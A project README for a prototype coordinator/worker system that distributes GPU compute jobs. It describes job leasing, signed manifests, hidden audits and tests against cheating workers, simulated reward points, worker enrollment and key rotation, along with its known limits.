# Boats N Hoes — Useful Compute MVP

This directory contains an early local coordinator/worker scaffold for the RX 470 useful-compute prototype. It is not a blockchain miner and does not use Ethereum consensus.

## Implemented (Phase 1: durable local MVP)

- FastAPI coordinator built by `create_app()`; all job state lives in SQLite (WAL mode), so jobs and leases **survive a coordinator restart**.
- Explicit job state machine: `queued → leased → accepted`, with `rejected`, `expired` and `failed` final states. Every transition is written to an `events` audit table.
- **Atomic claiming** with `BEGIN IMMEDIATE` transactions: two workers, or two coordinator processes on the same database, can't lease the same job.
- **Leases** (`LEASE_SECONDS`, default 60; since 0.5.69 at least the job's own time limit plus 30 s, see `lease-fit-v1` below): if a worker goes silent, its job is requeued. After `MAX_ATTEMPTS` (default 3) the job is marked `failed`. Wrong answers requeue the job until attempts run out, then it's `rejected`.
- **Idempotent submissions**: resubmitting the same accepted result returns the original receipt and is paid only once. A different worker submitting after acceptance gets `409`. Late submissions from a worker that lost its lease get `403`. Expired jobs get `410`.
- **The worker verifies the coordinator's Ed25519 manifest signature** (HMAC-SHA256 until 0.5.9), the payload hash, the task type and the deadline before it executes anything. A job signed by a different coordinator is refused.
- `GET /v1/ledger` includes job counts and `consistency_problems`, an invariant check an auditor can run at any time. `GET /v1/jobs/{id}` shows a job's status and audit trail.
- A local CPU demo worker that runs a deterministic SHA-256 task (a test fixture, not useful work).
- Vulkan device-enumeration diagnostic helper.
- 13 tests: restart persistence, lease expiry and requeue, retry exhaustion, job expiry, wrong worker, duplicate and conflicting submissions, malformed results, 20-thread concurrent claims, tampered or foreign manifests, and secrets kept out of API responses.

## Implemented (Phase 2: task interface + pinned models)

- **Pluggable task executors** (`app/tasks.py`). Every job type implements `validate`, `available`, `execute` and `verify`. The coordinator validates payloads when a job is created, and workers only advertise task types they can actually run.
- **Verdicts state how much they prove.** `exact` means the coordinator recomputed or fully checked the answer (`demo:sha256`). `schema-only` means the result is well-formed but unproven (`llm:generate`). Receipts and the ledger record `verifier_method`, `confidence` and `needs_audit`.
- **`llm:generate` task** for small text generation via llama.cpp: greedy decoding (temperature 0), a fixed seed, `max_tokens` capped at 256, and a 5–300 s timeout. The worker re-hashes the model file before every run.
- **Pinned model registry** (`models/registry.json`, `app/model_registry.py`) records source URL, upstream, license, approximate size and minimum VRAM. A model can't be used until its sha256 and size are **pinned from a file you downloaded**. The first candidate, Qwen2.5-0.5B-Instruct Q4_K_M (Apache-2.0, ~400 MB), ships **unpinned**.
- **Opt-in download only:** `python -m app.model_registry download <id> <dir> --yes-download [--expect-sha256 HEX]`. Model weights are git-ignored. Since 0.5.58 the download and the pin are hardened against a hostile server or a damaged registry (see "fetching and pinning model files safely" below).
- Older Phase 1 databases are migrated in place.
- 32 tests in total.
- **Safer llama-cli runs (0.5.35, `llm-run-v1`, `app/llm_runner.py`).** The prompt goes to llama-cli in a private file (folder `0700`, file `0600`, deleted after the run), never on the command line where any local user can read it with `ps`. llama-cli gets a short allow-list environment (PATH, HOME, locale and temp settings, `VK_ICD_FILENAMES`, `VK_DRIVER_FILES`, `MESA_*`, `RADV_*`, `GGML_VK_*`; secret-looking names dropped), so `OPERATOR_TOKEN`, `SUBMITTER_TOKEN` or an enrollment code loaded from `.env` never reach it. `LLM_VK_DEVICE=N` pins the worker to one card (`GGML_VK_VISIBLE_DEVICES=N`); `LLM_GPU_LAYERS` (default 99) and `LLM_THREADS` set `-ngl` and `-t`; a bad value stops the worker offering `llm:generate`. Every run uses context size 2048, stdin closed, at most 64 KiB of output and the job's timeout; on timeout the whole process group is stopped. Failures raise a short reason that never contains the prompt, and `demo_worker.py` skips that job (the lease runs out and another worker gets it) instead of crashing. 26 tests with a **fake** llama-cli script; no model has run here. The flag names follow llama.cpp's `llama-cli`; if a newer build splits plain completion into `llama-completion`, point `LLAMA_CLI` at that. Phase 3 has to confirm both on the rig.

## Implemented (Phase 4: audits, tie-breakers and challenges)

A result hash is not proof that a GPU ran a model. Phase 4 adds the ways the coordinator gathers evidence anyway. Every check is tested in software only; none has run against real GPU output yet.

- **Hidden re-run audits.** When an unproven (`schema-only`) result is accepted, the coordinator re-queues the same job for a *different* worker at rate `AUDIT_RATE` (default 0.25, chosen with the OS's secure randomness). The original worker can never claim its own audit. The audit job is created in the same database transaction as the acceptance, and it gets the same time window as the original, so its deadline doesn't give it away.
- **Trust tiers for the audit rate** (`audit-tier-v1`, threat #1, since 0.5.15). The rate depends on the worker's own record, read from the ledger at the moment it submits: a rig with a **strike** (any `failed-challenge` or `outvoted` result) is `suspect` and re-checked at `AUDIT_RATE_SUSPECT` (default 1.0, every result); a rig with fewer than `AUDIT_NEW_UNTIL` (default 5) results that passed an independent check (`confirmed` or `passed-challenge`) is `new` and re-checked at `AUDIT_RATE_NEW` (default 0.5); everyone else is `established` at `AUDIT_RATE`. The rate used is never below `AUDIT_RATE`. Tiers change how often a rig is checked, **never its points**. The tier is operator-only (trust report, `/v1/audits` lists the policy, `/v1/operator/health` names rigs with a strike); it is not in any event, envelope or receipt. Limits: two ring members who audit each other can "confirm" fakes and graduate out of `new` (threat #3); strikes don't expire in v1, and until real GPU output is measured (threat #13) an honest rig could be outvoted over a tiny difference and get one; more re-checks cost the other rigs compute. Software only, 7 tests. **Since 0.5.117** (`audit-tier-v2`, `AUDIT_TRUST_DAYS`, default 30) only recent checks count towards leaving `new`; see below.
- **Tolerance rules** (`results_agree` on each task): SHA must match byte for byte; AI text must match after collapsing whitespace. Anything else (one word, letter case) is a disagreement.
- **Outcomes.** Agreement marks both results `confirmed` with confidence `replicated`. Disagreement marks both `disputed` and their points are held. An audit that never runs (expires, fails, or is rejected) leaves the original `unaudited`. Audits never spawn audits.
- **Hidden tie-breakers** (`TIEBREAK`, default on). When an audit disagrees, the coordinator queues the same job for a *third* worker that is neither side of the dispute, in the same transaction and with the same time window. Majority of three: if the tie-breaker agrees with exactly one side, that side and the tie-breaker become `confirmed` and the other side becomes `outvoted` (points stay held). If it agrees with neither (or both), all three are `unresolved` and held for a person. If no third worker picks it up, the dispute stays held and a `tiebreak_not_run` event is recorded. Tie-breakers never spawn more audits or tie-breakers.
- **Random auditor assignment** (closes threat #4). An audit or tie-breaker is not first-come. The moment it is queued, the coordinator picks one eligible worker at random (OS secure randomness) and only that worker can claim it. Eligible means: not revoked, not excluded (directly or through its owner), and active, i.e. it asked for a job, sent a result or enrolled within `AUDITOR_ACTIVE_SECONDS` (default 300). If the pick doesn't claim it within `AUDIT_ASSIGN_SECONDS` (default 120), is revoked, or gives it back (lease timeout, rejected result), it is re-assigned at random, avoiding the previous pick when anyone else is eligible. If nobody is eligible yet, the audit waits and is assigned on the next request. Polling faster no longer wins more audits. The pick is recorded as a private `auditor_assigned` event and shown to the operator in `/v1/audits`; workers never see it.
- **Audit follow-through** (threat #4 follow-up, since 0.5.17). Random picks stop a rig from *grabbing* audits, but a rig can still *let go* of ones it doesn't like and they move on to someone else. The trust report (`/v1/workers/{id}/trust`) now has `audit_follow_through`: how many audits/tie-breakers the rig was `assigned`, how many it `completed`, and how many it dropped, split into `not_claimed` (never picked up within `AUDIT_ASSIGN_SECONDS`, logged as a private `audit_assignment_expired` event), `lease_expired` (took it, then went silent) and `refused` (its result failed the shape check). **Since 0.5.37 (`follow-through-v2`):** a pick that was busy taking *other* jobs during its window is counted as `not_reached`, not as a drop. Jobs go out oldest first, so work queued before the audit comes first; an online rig that is working through that backlog never sees the audit and has no say in it, so it isn't flagged for it. Only leases inside the window count (work taken before the pick doesn't excuse going silent after it). A rig picked again for the same audit is judged on its latest pick only, a lease that ran out is never counted twice, and a pick the operator revoked is not a drop. `/v1/operator/health` lists every rig's drop count in `audit_dropouts` and warns about rigs at or above `AUDIT_DROP_WARN` (default 3). Lifetime counts, operator-only, and they change **nothing** about points or audit rates: a rig that just went offline looks exactly like one skipping checks on purpose, so this is a reason to look, not proof. Software only, 12 tests.
- **Who gets picked to audit** (`auditor-pick-v1`, threat #4 and #6, since 0.5.23). Random picks treat every eligible rig the same, so a rig that was just caught cheating (`suspect` under `audit-tier-v1`) still checks other rigs' work and can be the deciding vote in a tie-breaker. `AUDITOR_PICK=trusted-first` changes the pick for audits and tie-breakers: still random, but only among the most trusted tier that has an eligible rig, in the order `established`, `new`, `suspect`. A rig with a strike only audits when nobody else is eligible (better than no check at all). Tiers are worked out at the moment of each pick, the previous pick is still avoided first (so a silent established rig hands over to a `new` one, not straight back to itself), and same-owner, revoked and inactive rigs stay excluded as before. Hidden tests aimed at a rig or tier are unchanged. The private `auditor_assigned` event notes the pool (`candidates=1 pool=established`); ledger copies drop event details as before. `/v1/audits` shows the rule under `audit_policy.auditor_pick`, operator health shows `auditor_pick` and, while it's `uniform` and some rig has a strike, warns that the rig can still audit others. **Off by default (`uniform`)**: audit and tie-breaker work pays the same points as normal work, so `trusted-first` shifts that share toward established rigs, and a ring that has graduated its rigs to `established` (threat #3) gets more of the audits, not fewer. Switching it on is the owner's call. Software only, 11 tests.
- **Who may settle a dispute** (`tiebreak-trust-v1`, threat #6, since 0.5.34). A tie-breaker that sides with one of the two disputed results normally decides the case: the odd one out is `outvoted` (a strike). If the tie-breaker and the rig it agrees with are in the same ring, two colluders outvote an honest rig. `TIEBREAK_DECIDES=established-only` lets a majority settle the dispute only when *both* rigs on the winning side (the tie-breaker and the rig it sided with) are `established` under `audit-tier-v1`, judged from their records just before the vote. Otherwise all three results stay `disputed` (held), nobody gets a strike, a private `tiebreak_held_for_review` event records which side it agreed with and each rig's tier, and the case shows up in the review queue as `needs_review`. Three different answers stay `unresolved` as before. Hidden from workers (the public bucket is `held` either way, and the event is private); ledger copies drop its detail. `/v1/audits` shows the rule under `audit_policy.tiebreak_decides`, operator health shows `tiebreak_decides`. **Off by default (`always`)**: while every rig is new, every dispute would wait for a person, and there is still no override for held points (scoring v2), so switching it on is the owner's call. It doesn't help against a ring whose rigs are already `established`. Software only, 11 tests.
- **Vouch check** (threat #3, `vouch-check-v1`, since 0.5.43). A colluding auditor that confirms a friend's fake answer leaves both results `confirmed`, and nothing looks wrong. Once the friend is caught (a strike: failed hidden test or outvoted), its earlier agreements are worth a second look. `GET /v1/operator/vouches` (or `python -m app.vouches [--json]`, which opens the database read-only) lists the `caught_rigs`; each `case` where a caught rig's answer agreed with another (original, audit or tie-breaker, with rig, owner label and points); `leads`: every rig that agreed with a caught rig, how often and with whom, how many hidden tests it has passed, caught pairs first (`also_caught`); and `weak_confirmations`: confirmed results whose only independent agreement came from a caught rig, with their points. Operator health adds `vouches` and warns about `unchecked_leads` (not revoked, not caught themselves, never passed a hidden test) with the next step: aim a hidden test at each (`target_worker`). Honest rigs show up as leads too (a cheater is often honest on most jobs), so a lead is a reason to check, not evidence. **Read-only**: no points, statuses, tiers or picks change; what should happen to weakly confirmed points is scoring v2 (owner decision). No prompts or answers in the report, but it names who audited whom, so it is operator-only. Software only, 12 tests.
- **Following up the leads** (threat #3, `lead-tests-v1`, since 0.5.44). Each lead in the vouch check now also shows `open_aimed_tests` (hidden tests aimed at it by name that it can still take, before their deadline) and `task_types` (the kinds of job it agreed on), and the report adds `leads_to_test`: unchecked leads with no aimed test waiting. `OPERATOR_TOKEN=... python -m app.challenge_pool issue-leads --pool <private file> --url <coordinator> [--max 10] [--task T] [--dry-run]` reads that list and aims **one** test from your private pool at each rig on it, of a task type it agreed on (or `--task`). Every pool rule still holds (crossed off before sending, put back only on a clear refusal, revealed tests retired and another one tried). Running it again leaves rigs that already have a test waiting alone, so tests don't pile up on one rig; a test that ran out its deadline unanswered lets the rig be picked again. It refuses a coordinator older than this (no `leads_to_test`), stops at the first refusal, and prints rig names and job ids only. `--dry-run` sends nothing and doesn't touch the pool. Operator health's vouch warning says how many leads already have a test waiting. Since 0.5.95 (`lead-owner-v1`) a lead whose owner runs other active cards gets its test aimed at the owner instead (one per person per run, `--by-name` for the old aim). Changes who gets tested, never points. Software only, 18 tests; run against a real uvicorn coordinator (dry run and wrong-token refusal) with no leads, because leads need confirmed AI jobs and so llama-cli and a model.
- **Operator review queue** (threat #7, since 0.5.18). Some held points can't be settled by the software: a dispute whose tie-breaker never ran (often only two rigs online) or was never scheduled (`TIEBREAK=false`), an `unresolved` three-way disagreement, and a failed hidden test (cheat, wrong model, or honest GPU differences). `GET /v1/operator/review` (or `python -m app.review [--all] [--json]`, which opens the database read-only) lists every case with points held: its `stage` (`needs_review`, `waiting` for a tie-breaker, or `decided_by_majority`, listed for spot checks because two colluding rigs can outvote an honest one), why, the input, every answer side by side with the rig, owner label and strike count, which answers agree under the task's own tolerance rule, points held and how long. `?needs_person_only=true` hides the rest. `/v1/operator/health` adds `review` counts and a warning when anything needs a person. **Read-only**: there is no override; what a person's decision should do to points is part of scoring v2 (owner decision). It shows answers and hidden tests' expected answers, so it is operator-only and never logged. Software only, 13 tests.
- **Hidden challenge jobs.** The operator queues a known-answer job with `POST /v1/challenges`. Workers get the same envelope, the same receipt and the same audit-trail events as normal work. A wrong (but well-formed) answer is accepted on the surface, so a cheater can't tell they were caught, and recorded as `failed-challenge` with points held.
- **Aimed hidden tests** (threat #1 and #8, since 0.5.21). A normal hidden test goes to whichever rig asks first, so you can't make sure the brand-new rig, or the one that was just caught, is the one that gets tested. `POST /v1/challenges` now takes one optional target:
  - `"target_worker": "rig-c"`: only that rig can take it, until the job's own deadline, even if it is offline for a while. Unknown rig `404`, revoked rig `409`. If you revoke it later, the test waits and nobody else gets it.
  - `"target_tier": "new"` (or `suspect`, `established`): a random **active** rig in that `audit-tier-v1` tier, worked out at the moment it is handed out. If the pick doesn't show up within `AUDIT_ASSIGN_SECONDS`, another rig in the same tier gets it. If no rig is in that tier yet, it waits.
  - `"target_owner": "pat"` (since 0.5.94, `owner-aim-v1`, ledger format 3): a random **active** rig of that person (owner label, matched without letter case), and any of their other eligible rigs may take it in the pick's place, so none of their cards sees itself passed over. No rig with that label `404` (a label that differs only by case or `. _ -` is named in the answer), every rig revoked `409`. If none of their rigs is active, it waits for one to come back.
  - Setting more than one is refused (`422`); setting none keeps the old first-come behaviour.
  The rig gets the same envelope as any job and can't see the target. Who was picked is recorded privately (`test_assigned`, `test_unassigned`, `test_assignment_expired`), never in the public job view or the logs, and kept separate from audit follow-through counts. `/v1/audits` shows each test's `target`; `/v1/operator/health` adds `aimed_tests` (`open`, `waiting_for_rig`) and a warning when one has no rig. Ledger copies drop the target (tiers are operator-only); copies made before 0.5.21 still check cleanly. Two new consistency checks: an aimed test taken by a rig it wasn't assigned to, or by a rig other than the one it names. It changes **who gets checked**, never points. 15 tests.
- **A private stock of hidden tests** (`test-pool-v1`, threat #1, #8 and #11, since 0.5.33). Aimed tests only exist if you write them, one request at a time, and each one should be fresh. `python -m app.challenge_pool` keeps prepared tests (input + known answer) in one private file and sends them a few at a time:
  - `init --pool FILE` makes the file readable by you only (`0600`), refuses an existing file and any folder inside a git repo (the answers must never be committed). Every later command refuses the file if other users can read it.
  - `add --pool FILE --file tests.jsonl` takes one JSON object per line (`task_type`, `payload`, `expected_result`) and checks each one the way the coordinator will: known task type, same size limits, the task's own payload check (for `llm:generate`, the model must be pinned on this machine) and the answer must pass the task's own verifier. An input already in the pool, or used before, is skipped, and since 0.5.39 so is a near copy of one (same words ignoring case, spacing, punctuation and settings like the seed). `make-demo --count N` adds SHA-256 practice tests (only good for rehearsing: the coordinator recomputes those answers anyway).
  - `status --pool FILE [--json]`: counts only, never an input or answer; says when it's running low.
  - `issue --pool FILE --url URL --count N [--task T] [--tier new|suspect|established | --owner LABEL | --worker RIG] [--ttl S]` with `OPERATOR_TOKEN` in the environment picks tests at random (secure randomness) and queues them through `POST /v1/challenges`. Leave `--ttl` out (since 0.5.86, `test-window-v1`) so the coordinator gives each test the deadline window of recent normal work. No points are sent, so `POINTS_TABLE` decides them like for normal work. Each test is **crossed off and saved before it is sent**, so a crash or lost connection can never send it twice (it shows as `sending` or `unknown`). It goes back into the pool only when the coordinator clearly refused it and created nothing (`401`, `403`, `404`, `409` revoked rig, `422`, `429` after 5 tries, `503` paused); a test refused because a ledger copy revealed its input or a near copy of it (`409`, `test-reuse-v1`/`v2`) is retired instead; one none of the aimed rigs can run (`409`, `aim-fit-v1`, since 0.5.99) goes back and that task type is skipped for the rest of the run while other types are tried. It stops at the first problem rather than burning through the pool. Exit 0 all sent, 1 stopped or unsure, 2 refused.
  - `reclaim --pool FILE --url URL [--dry-run]` (since 0.5.100, `reclaim-unseen-v1`) puts back tests that expired before any rig took them. `issue` keeps a copy of each issued test in the pool file until its fate is known; `reclaim` reads each one's public job page (no operator token sent) and puts it back only when it says `expired` with `attempts` 0 and no `job_leased`; any other end deletes the copy. Exit 0 done, 1 stopped, 2 refused.
  - The pool file is rewritten whole and swapped in, so a crash leaves the old or the new file, never half. It holds the answers: keep it off worker machines and out of backups other people can open.
  It doesn't write good tests: an `llm:generate` answer has to come from running the pinned model yourself (Phase 3). 29 tests; 16 rules switched off one at a time, each caught. Run once against a real coordinator here with SHA-256 practice tests (2 aimed at `tier:new` queued, unknown rig and paused coordinator refused with the tests put back, no input in the log). Software only.
- **Operator endpoints** (`/v1/challenges`, `/v1/audits`, `/v1/workers/{id}/trust`, `/v1/operator/review`, `/v1/operator/vouches`, `/v1/operator/health`) require the `X-Operator-Token` header to match `OPERATOR_TOKEN`. If the token isn't set, they are disabled.
- **Public ledger** (`GET /v1/ledger`) adds `points_by_status`: confirmed, pending, unverified, held. Challenge outcomes are folded into confirmed/held so the public view doesn't reveal which jobs were challenges. The public job view hides audit and challenge events. **Since 0.5.38 (`public-delay-v1`, threat model #14):** folding alone wasn't enough, because *when* points land gave hidden tests away: normal AI work lands in pending/unverified, while a hidden test lands straight in confirmed (passed) or held (failed), so a rig reading the totals just before and after submitting knew at once. Now every result counts as `pending`, and its `confidence` is withheld (`null`, `settlement_visible: false`), for `PUBLIC_SETTLE_DELAY_SECONDS` (default 3600) after it was accepted, whatever kind of job it was; that also stops an auditor seeing its result flip to `replicated` and learning its job was a re-check. The response says `view: public-delayed` and the delay. With the operator token the same endpoint is live (`view: operator-live`; a wrong token is refused and counts toward the lock-out). `total_simulated_points` and job counts are not delayed. `0` restores the live view and operator health warns. 11 tests; 9 ways of breaking it, each caught. Software only. **Since 0.5.40 (`public-no-hashes-v1`):** public entries no longer carry `result_hash` (the sha256 of the answer). A re-check that agrees has the same hash as the job it re-checked, so the hash paired the two for anyone, at once and forever: a rig could count how often its own work is re-checked, an auditor could find its own hash on another rig's row and know its job was a re-check (undoing the withheld `confidence`), and a passed hidden test showed the hash of the expected answer. The hash isn't in `/health` or `GET /v1/jobs/{id}` either. The response lists `public_rules` and `hidden_fields`; the operator view keeps the hashes; `PUBLIC_SETTLE_DELAY_SECONDS=0` doesn't bring them back. Ledger copies already blanked them. 6 tests; 3 ways of breaking it, each caught.
- New consistency checks: a pending audit with no open audit job, a job leased to an excluded worker, a worker auditing its own result, a worker breaking a tie on its own dispute, an outvoted/unresolved result with no tie-breaker behind it, and an audit or tie-breaker taken by a worker it wasn't assigned to.
- 19 tests for Phase 4 plus 9 for random assignment (82 in total), including an in-place migration of a Phase 2 database and a tampered-database check.
- **Written threat model:** [`docs/VERIFICATION-THREAT-MODEL.md`](../docs/VERIFICATION-THREAT-MODEL.md) lists each attack, today's defense, what is still open, and the order of fixes.

## Implemented (Phase 5: simulated reward reports)

Off-chain points only. Nothing is minted, sent or promised.

- **Versioned scoring rule** `sim-points-v1` (`app/rewards.py`), integer math only. Each accepted result sits in one public bucket: `confirmed` and `unverified` are payable; `pending` (a hidden re-run is still queued) and `held` (disputed, outvoted, unresolved, or a failed hidden test) are not. Unverified work counts because spot-checking only works if unsampled honest work is paid. v1 has no extra penalty for a caught cheater.
- **Optional penalty rule `sim-points-v2-forfeit` (0.5.36, threat #15, off by default).** Set `REWARD_SCORING=sim-points-v2-forfeit` (or `python -m app.rewards report --scoring sim-points-v2-forfeit`). A rig is `struck` for a period if any of its results accepted in that period failed a hidden test or was outvoted by a tie-breaker; a struck rig forfeits its `unverified` points for that period. `confirmed` points (work that passed an independent check) are never forfeited, and held cases with no strike (`disputed`, `unresolved`, a tie-breaker held for a person) cost nothing. Each worker row gains `struck` and `forfeited_points`, totals gain `forfeited_points`; entries are unchanged, so the report still never says which result was the strike or that it was a hidden test. The rule version is in the signed fields and in `report_sha256`, so `verify` rebuilds with the same rule, also from a shared ledger copy. v1 reports keep their exact shape and hashes. Operator health shows `reward_scoring`; an unknown value stops the coordinator at start. **Choosing it is the owner's call.** Limits: it only reaches the period of the strike (a cheater who fakes in one period and gets caught in the next keeps the first period's points); a rig learns that one of its held results counted as a strike; and honest rigs can be struck by real GPU differences until Phase 3 measures them (#13). Software only, 13 tests.
- **Per-worker report** for a period (`since <= accepted_at < until`): accepted results, points per bucket, payable points, and activity (leases, rejected answers, lease timeouts, bad submissions).
- **Auditable and reproducible.** The report carries `report_sha256` over its canonical JSON. The same ledger and the same period always give the same hash. `python -m app.rewards verify report.json --db <db>` re-runs it and lists any entry that differs, and catches an edited report file.
- **Self-checks** in every report: the ledger's consistency problems, and whether per-worker sums match the totals.
- **Never leaks hidden checks.** Reports list job ids, buckets, verifier method and confidence only: no job kinds, results, payloads, expected answers or secrets.
- **Operator-only** (`GET /v1/rewards/report`, needs `X-Operator-Token`). A live per-job view would let a worker see a "held" right after submitting and guess it was a hidden test. Publish a report only after its period has closed.
- Statuses are read when the report is built, so a pending re-run that settles later changes the report for the same period; `verify` says so.
- 10 tests for Phase 5 (61 in total). Also run end to end with a real coordinator process, two demo workers, the HTTP endpoint and the CLI `report`/`verify`.

Build and check a report:

    python -m app.rewards report --db ./data/prototype.sqlite3 --since 0 --until 1800000000 --out report.json
    python -m app.rewards verify report.json --db ./data/prototype.sqlite3

**Fraud risks that remain (be honest about these):**
- **Collusion.** Two workers run by the same person can agree on a wrong answer. Agreement is evidence, not proof. Workers now need an operator code and a per-worker key, and same-owner workers never audit each other, but a person who gets codes under several names is still a ring. In a tie-breaker, two colluders can even outvote an honest auditor.
- **Rings with many enrolled rigs.** Audits now go to a random eligible rig (fixed in 0.5.8), but a ring that keeps more rigs active still gets more of the draws.
- **Repeated payloads.** An audit has the same payload as the original. Colluding workers who compare notes could spot it.
- **Trusted coordinator.** The coordinator picks auditors, stores expected answers, and could lie about all of it. Signed reward reports (0.5.11) stop anyone from editing a report after it's issued, but the coordinator can still sign wrong numbers.
- **Real GPU nondeterminism is unknown.** The whitespace-only tolerance is a guess until two real rigs produce output for the same job. It may need loosening (or a different check) after Phase 3. Since 0.5.112 the measuring tool is ready (`python -m app.repeat_check`, see "Repeat check for AI answers" below); nothing has been measured yet. Since 0.5.113 every comparison records the rule's name, so changing the rule later can't silently re-judge old cases (see "Tolerance rules have names" below).
- **Two rigs aren't enough for a tie-breaker.** With only two workers online, a dispute stays held until a person looks at it.

**Not done yet:** `llm:generate` has **never run** on project hardware: no llama.cpp build, no downloaded model and no RX 470 test yet (Phase 3). Inference results are only checked for shape (`schema-only`). Phase 4 re-run audits are needed before they mean anything.

To try inference on a GPU box later:

    # copy the file's SHA256 from its page on Hugging Face (Files > the .gguf file)
    python -m app.model_registry download qwen2.5-0.5b-instruct-q4_k_m ./models --yes-download --expect-sha256 <SHA256>
    python -m app.model_registry pin qwen2.5-0.5b-instruct-q4_k_m ./models/Qwen2.5-0.5B-Instruct-Q4_K_M.gguf --expect-sha256 <SHA256>
    LLAMA_CLI=/path/to/llama-cli MODEL_DIR=./models python demo_worker.py

**Still missing (honest limits):** anyone who can reach the API can create normal jobs, and owner labels depend on the operator handing out codes carefully. The coordinator is trusted. (The old shared-secret forgery risk is fixed in 0.5.9: see asymmetric manifest signatures below.) An inference adapter exists (Phase 2) but is untested on real hardware, and there is no RX 470 validation yet (Phase 3).

## Implemented: per-worker keys and authenticated registration

Closes threat-model item #2 *as far as the operator hands out codes carefully*. Tested in software only.

- **One-time enrollment codes.** The operator makes a code tied to an `owner` label (the person or group running the rig) with `POST /v1/enrollments` (needs `X-Operator-Token`) or `python -m app.workers enroll --owner <label>`. A code works once and expires (default 24 h, at most 7 days).
- **Per-worker keys.** A rig sends the code once to `POST /v1/workers/register` and gets its own random key back (`bnhw_…`, 256 bits). The key is shown once; the coordinator stores only its sha256, and never stores codes in plain text either.
- **Every claim and submit needs the key** (`Authorization: Bearer <key>`). The worker id comes from the key. Naming a different worker id gets `403`, a missing or unknown key gets `401`. One rig can't claim or submit as another.
- **No take-overs.** A code can't be used to grab a worker id that already has a key (`409`, and the code is not used up). An existing worker changes its capabilities by registering again with its own key, and gets no new key.
- **Revocation.** `POST /v1/workers/{id}/revoke` (operator) or `python -m app.workers revoke <id>` blocks the key at once and puts any job the worker is holding back in the queue. Its past results stay for the operator to review. A revoked worker id can't re-enroll.
- **One owner never checks itself.** Hidden re-runs and tie-breakers are closed to every worker with the same owner as the worker(s) they exclude, not just the same worker id. A new consistency check flags any job given to a same-owner worker. Since 0.5.79 (`owner-name-v1`) labels are saved in lower case and compared ignoring case, and look-alike labels and worker ids are refused (see below).
- `python -m app.workers list` shows each worker's owner and whether it is active, revoked, or keyless. The trust report shows `owner` and `revoked`. Keys never appear in any API response, listing or log.
- `python -m app.workers near` lists owner labels already in the ledger that are close to each other, like `bob` and `bobby` (`owner-near-v1`, 0.5.120; read-only, a hint only).
- Older databases are migrated in place. Workers registered before this change have no key and must enroll with a code (same worker id is fine).
- The demo worker saves its key to `./data/worker-<id>.key` (owner-only file permissions, git-ignored) on the first run and reuses it after.
- 12 new tests (73 in total). Also run end to end with a real coordinator process: one code from the API, one from the CLI, two demo workers, a reused code refused, a saved key reused, and a revoked worker refused.

**What this does not fix:** owner labels are only as honest as the operator's hand-out. One person who talks the operator into several codes under different names is still a Sybil ring. There is no proof of personhood. (Until 0.5.19 there was also no rate limit on the API and anyone could queue normal jobs; both are fixed, see "who may queue jobs" below.)

**Your two RX 470s:** if both cards get the same owner label, they will never audit each other, so with only those two rigs online no audit ever runs. For a two-card test, enroll them under two labels (for example `owner-gpu0` and `owner-gpu1`) and remember that agreement between two cards you own proves less than agreement between strangers.

## Implemented: asymmetric manifest signatures (threat model #9)

Tested in software only (0.5.9).

- **Only the coordinator can sign jobs.** It holds an Ed25519 private key in `./data/coordinator-signing.key` (or `COORDINATOR_SIGNING_KEY_FILE`), created on first start with owner-only permissions. The coordinator refuses to start if other users on the machine can read the file. Signatures look like `ed25519:<128 hex>`.
- **Workers hold no secret.** They check signatures with the coordinator's public key from `GET /v1/coordinator/key` (public key + a short fingerprint like `0c74-ea31-24dd-92f4`). Before, every worker had the same HMAC secret, so any worker could sign fake jobs for the others.
- **Pinning.** The demo worker saves the public key on first contact (`./data/coordinator.pub`, owner-only) and prints its fingerprint so the rig owner can compare it with the operator's. If the coordinator ever serves a different key, the worker stops instead of trusting it. For a stronger first run, the operator gives the key out of band: `--coordinator-key` or `BNH_COORDINATOR_KEY`. Since 0.5.118 (`first-contact-v1`) that out-of-band step is required for a coordinator on another machine (or `--expect-fingerprint`, or an explicit `--trust-first-contact`); see "First contact with a coordinator on another machine" below. Since 0.5.170 (`proxy-env-v1`) "this machine" really is this machine: a proxy set in the environment is never used for it, so a proxy can't answer as a local coordinator. Since 0.5.171 (`ca-file-v1`) a certificate list named by `SSL_CERT_FILE`/`SSL_CERT_DIR` that other accounts can change stops the worker before it sends anything over https.
- `python -m app.signing` prints the public key and fingerprint for the operator to share.
- `PROTOTYPE_SECRET` is no longer used; the coordinator logs a warning if it is still set.
- 7 new tests (89 in total), including a worker that tries to sign a job with its own key, a genuine signature copied onto another job, legacy HMAC signatures, and an impostor coordinator. Also run end to end: coordinator + demo worker (first-contact pin, job accepted), then a second coordinator with a new key on the same address (worker refused to run).

**Limits:** jobs created before 0.5.9 carry the old HMAC signature and are refused by new workers, so start with a fresh database. Replacing the key file by hand breaks every worker's pin; use the rotation tool below instead (0.5.16). First-contact pinning trusts whatever answers the first time; since 0.5.118 it only happens on its own for a coordinator on this machine. The same key also signs closed-period reward reports since 0.5.11 (see below); it still does not sign the raw ledger.

## Implemented: planned key rotation (threat model #9 follow-up)

Tested in software only (0.5.16).

- **`python -m app.key_rotation rotate`** (stop the coordinator first; since 0.5.123 it refuses while one is running, see `key-lock-v1` below) makes a new Ed25519 key and writes a **handover**: old public key → new public key, a sequence number and a time, **signed by both keys** (`purpose: bnh-coordinator-key-rotation/1`, so it can never pass as a job or report signature). The handover is added to the public file `coordinator-signing.key.history.json` next to the key, then the new key replaces the old one. The old private key is not kept. `python -m app.key_rotation show` lists the handovers.
- **Workers follow it on their own.** `GET /v1/coordinator/key` now also returns `rotations`. A demo worker whose pinned key differs from the served one checks the chain of handovers from its pin to the served key (every step signed by both keys, numbered 1, 2, 3..., each starting where the last ended, no key reused, forward only) and only then updates its pin. Anything else and it stops, as before.
- **Queued jobs keep working.** A job signed before the rotation is re-signed with the new key when a worker claims it, but only if its old signature checks out against a key this coordinator handed over from. A job signed by anyone else (for example a row edited in the database) is sent unchanged, so the worker refuses it. Each re-sign is logged (`job_resigned`, old → new fingerprint).
- **Crash-safe.** The new key waits in `coordinator-signing.key.next` until the handover is saved. If the machine dies before the handover is saved, nothing changes and the next `rotate` starts fresh. If it dies after, the coordinator refuses to start ("rotation was interrupted") and re-running `rotate` finishes the same handover instead of making a second one. The coordinator also refuses to start if the key file doesn't match the end of its history.
- Operator health shows `signing_key_rotations`.
- 10 new tests (168 in total). I switched off ten rules one at a time (old-key signature, new-key signature, numbering, linking, no reuse, the start-up history check, finishing an interrupted rotation, the worker's chain check, re-signing on claim, refusing to re-sign a foreign signature) and a test failed every time. Also run end to end: coordinator + demo worker pinned key A, a job queued, coordinator stopped, `rotate`, restarted on key B; the worker followed the handover, the queued job was re-signed and accepted.

